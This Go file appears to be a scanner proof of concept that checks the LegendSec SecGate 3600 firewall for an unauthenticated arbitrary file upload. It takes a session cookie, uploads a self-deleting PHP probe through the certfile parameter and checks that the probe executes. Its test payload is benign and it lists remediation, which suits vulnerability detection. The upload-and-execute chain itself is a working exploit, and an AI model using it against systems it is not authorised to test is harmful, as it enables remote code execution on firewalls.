//go:build ignore

// @meta:Name=网神 SecGate 3600 防火墙 index 任意文件上传
// @meta:Level=critical
// @meta:Description=网神 SecGate 3600 防火墙首页 / 未认证即可获取 __s_sessionid__ 会话 Cookie，且 certfile 参数存在任意文件上传：上传文件名与会话 ID 拼接后落到 attachements 目录下可直接访问执行。
// @meta:Description+=本 POC 先从首页 Set-Cookie 提取 __s_sessionid__，以其命名上传 .php 文件（内容为回显 md5(233) 固定值并自删除，无任何实际危害载荷），再请求 /attachements/{sid}.php 验证解析执行；判定依据为响应中出现 md5(233) 的固定值 e165421110ba03099a1c0393373c5b43。
// @meta:Solution=升级防火墙固件到官方修复版本；限制 certfile 上传目录的可执行权限，对上传文件名与内容做白名单校验，未认证会话禁止调用配置保存类接口。
// @meta:Lang=hardware
// @meta:Tags=fileupload,rce
// @meta:Confidence=88
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=LegendSec SecGate 3600 Firewall index Arbitrary File Upload
// @meta:Description.en=The SecGate 3600 firewall index page issues an unauthenticated __s_sessionid__ cookie, and the certfile parameter allows arbitrary file upload into the attachements directory. This POC uploads a self-deleting PHP probe echoing md5(233) and verifies execution via the fixed digest e165421110ba03099a1c0393373c5b43.
// @meta:Solution.en=Upgrade to patched firmware; restrict execution in upload directories, whitelist uploaded filenames/contents, and require authentication for configuration-save actions.

package main

import (
	"scan"
)

// baseURL 从 Flow.URL 提取 scheme://host[:port]
func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}

	// 步骤1：访问首页提取未认证即可获得的 __s_sessionid__
	resp := scan.HTTP("GET", base+"/", nil, "")
	if resp.Error != "" || resp.StatusCode == 0 {
		return
	}
	sid := scan.RegexExtract(scan.Join(resp.Cookies, "\n"), `__s_sessionid__=([^;]+)`)
	if sid == "" {
		sid = scan.RegexExtract(resp.Headers["set-cookie"], `__s_sessionid__=([^;]+)`)
	}
	if sid == "" {
		return
	}

	// 步骤2：以会话 ID 命名上传自删除 PHP 探针
	b := "tsconv" + scan.RandAlpha(12)
	php := "<?php echo(md5(233));unlink(__FILE__);?>"
	body := "--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"certfile\";filename=\"" + sid + ".php\"\r\n" +
		"Content-Type: text/plain\r\n\r\n" +
		php + "\r\n" +
		"--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"submit_post\"\r\n\r\n" +
		"sec_web_auth_custom_setting_confsave\r\n" +
		"--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"certfile_r\"\r\n\r\n" +
		"file\r\n" +
		"--" + b + "--\r\n"
	resp2 := scan.HTTP("POST", base+"/", map[string]string{
		"Cookie":       "__s_sessionid__=" + sid + ";",
		"Content-Type": "multipart/form-data; boundary=" + b,
	}, body)
	if resp2.Error != "" || resp2.StatusCode == 0 {
		return
	}

	// 步骤3：请求上传后的 PHP 文件验证解析执行
	url3 := base + "/attachements/" + sid + ".php"
	resp3 := scan.HTTP("GET", url3, map[string]string{"Cookie": "__s_sessionid__=" + sid + ";"}, "")
	if resp3.Error != "" || resp3.StatusCode == 0 {
		return
	}

	// md5(233) 固定值判定
	if resp3.StatusCode == 200 && scan.Contains(resp3.Body, "e165421110ba03099a1c0393373c5b43") {
		scan.Report(scan.VulnFinding{
			Name:     "网神 SecGate 3600 防火墙 index 任意文件上传",
			Detail:   "未认证会话可通过 certfile 参数上传任意 PHP 文件至 attachements 目录并被解析执行，导致远程代码执行",
			Evidence: "上传 /attachements/" + sid + ".php 后访问返回 md5(233) 固定回显 e165421110ba03099a1c0393373c5b43（探针已自删除）",
			Level:    "critical",
			URL:      url3,
		})
	}
}
